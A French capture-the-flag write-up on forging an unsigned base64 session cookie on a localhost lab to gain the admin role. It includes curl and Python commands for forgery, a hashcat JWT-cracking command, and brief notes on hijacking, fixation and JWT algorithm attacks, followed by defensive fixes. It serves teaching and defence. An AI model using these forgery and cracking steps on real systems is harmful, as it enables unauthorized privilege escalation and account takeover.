# Le Sceau Falsifiable — Attaque de Session

Challenge cible : **http://localhost:5008/** (cookie maison). Compte de test : `alice / alicepass123`.

## Résumé

Après connexion, le serveur pose un cookie `token` qui est juste du JSON encodé en base64 (`{"user": "alice", "role": "user"}`), **sans aucune signature cryptographique**. Le serveur fait confiance à ce que le cookie dit, tel qu'il arrive. Si rien ne garantit son intégrité, le client (toi) peut le modifier — l'encodage n'est pas du chiffrement, juste une représentation.

## Sous-types

### Tampering de cookie non signé
Le serveur stocke des données d'autorisation dans un cookie lisible et modifiable par le client, sans aucun mécanisme pour détecter une altération — exactement ce challenge. Décoder, modifier, réencoder suffit.

### Vol de session (hijacking)
Au lieu de forger un token, on vole celui d'une victime légitime (via XSS, un réseau non chiffré, un log qui fuite) et on le rejoue tel quel pour emprunter son identité — pas besoin de le comprendre ni de le modifier.

### Fixation de session
Le serveur accepte un identifiant de session fourni par l'attaquant AVANT l'authentification. L'attaquant piège la victime pour qu'elle se connecte avec cet id déjà connu de lui, puis l'utilise après coup — la victime s'authentifie, mais dans "la session de l'attaquant".

### JWT alg=none / confusion d'algorithme
Spécifique aux JWT signés : certaines bibliothèques mal configurées acceptent un token dont l'en-tête annonce `"alg":"none"`, sans signature à vérifier. Variante : confusion RS256 ↔ HS256 quand le serveur vérifie les deux types avec la même clé.

### Secret JWT faible
Le token EST signé (HS256), mais avec une clé secrète trop simple ou devinable — on la retrouve hors-ligne par brute force (`hashcat`), puis on signe n'importe quel faux token avec.

## 1. Lire son propre cookie

Après connexion, regarde la valeur du cookie `token` (onglet "Application/Storage" du navigateur, ou) :

```bash
curl -s -c cookies.txt http://localhost:5008/ -d "username=alice" -d "password=alicepass123"
grep token cookies.txt
```

Décoder (c'est du base64url) :

```bash
TOKEN="<valeur_du_cookie>"
python3 -c "import base64,sys;print(base64.urlsafe_b64decode(sys.argv[1]))" "$TOKEN"
# -> b'{"user": "alice", "role": "user"}'
```

## 2. Modifier et réencoder — devenir admin

```bash
python3 -c "
import base64, json
payload = json.dumps({'user': 'alice', 'role': 'admin'}).encode()
print(base64.urlsafe_b64encode(payload).decode())
"
```

Réutiliser ce nouveau cookie :

```bash
curl -s -b "token=<NOUVEAU_TOKEN>" http://localhost:5008/admin
```

Le flag apparaît : le serveur n'a aucun moyen de savoir que tu as trafiqué le cookie, puisqu'il n'y a pas de signature à vérifier.

## 3. Pourquoi un vrai cookie de session doit être signé

Un cookie signé (ex: Flask `session` standard, JWT signé en HS256/RS256) ajoute une signature calculée avec une clé secrète connue seulement du serveur. Modifier le contenu change le contenu signé, donc la signature ne correspond plus → le serveur rejette. **Signer, ce n'est pas chiffrer** : les données restent lisibles (base64 n'est pas du chiffrement), seule la modification est détectée.

## 4. Attaques classiques sur de vrais tokens signés (connaissances générales, pas ce challenge)

```bash
# JWT avec alg=none : certaines libs mal configurées acceptent un JWT sans signature
# si on change l'en-tête alg en "none" et qu'on retire la signature.

# JWT avec clé faible : si le secret HS256 est devinable/faible, on peut forger
# n'importe quel token en bruteforçant le secret.
hashcat -m 16500 jwt.txt wordlist.txt

# Confusion d'algorithme RS256 -> HS256 : si le serveur accepte les deux et utilise
# la même clé pour vérifier, on peut parfois signer un faux token HS256 avec la
# clé PUBLIQUE RS256 (qui, elle, est connue de tous).

# Outils
jwt_tool.py <token> -T                 # explorer/modifier un JWT interactivement
```

## 5. Session fixation / prédiction d'id (autre famille, connaissances générales)

Si l'id de session est prévisible (compteur, hash d'infos connues comme l'email+date), on peut parfois **calculer** l'id de session d'un autre utilisateur plutôt que le voler. Ou si le serveur accepte un id de session fourni par l'attaquant avant la connexion (fixation), on peut piéger la victime pour qu'elle se connecte avec CET id, que l'attaquant connaît déjà.

## Défense

- Toute donnée d'autorisation côté client doit être **signée** — la correction du challenge serait d'utiliser les sessions Flask standard plutôt qu'un cookie maison :

```python
from flask import session
app.secret_key = os.environ["SECRET_KEY"]  # fort, et JAMAIS codé en dur
session["user"] = username
session["role"] = "user"  # Flask signe automatiquement tout le contenu de session[]
```

- Ou mieux, une session opaque : seul un identifiant aléatoire part côté client, toutes les données (dont le rôle) restent en base/redis côté serveur — même une signature cassée ne révèle rien.
- Ne jamais faire confiance à un champ `"role"`/`"admin"` venant du client sans vérification serveur indépendante, signature ou pas.
- Cookies `HttpOnly` (bloque le vol via JS/XSS) + `Secure` (jamais en clair) + `SameSite=Strict/Lax` (limite le rejeu cross-site).
- Pour les JWT : forcer l'algorithme attendu explicitement à la vérification (jamais laisser le token dicter son propre `alg`), secret long et aléatoire, rotation régulière.
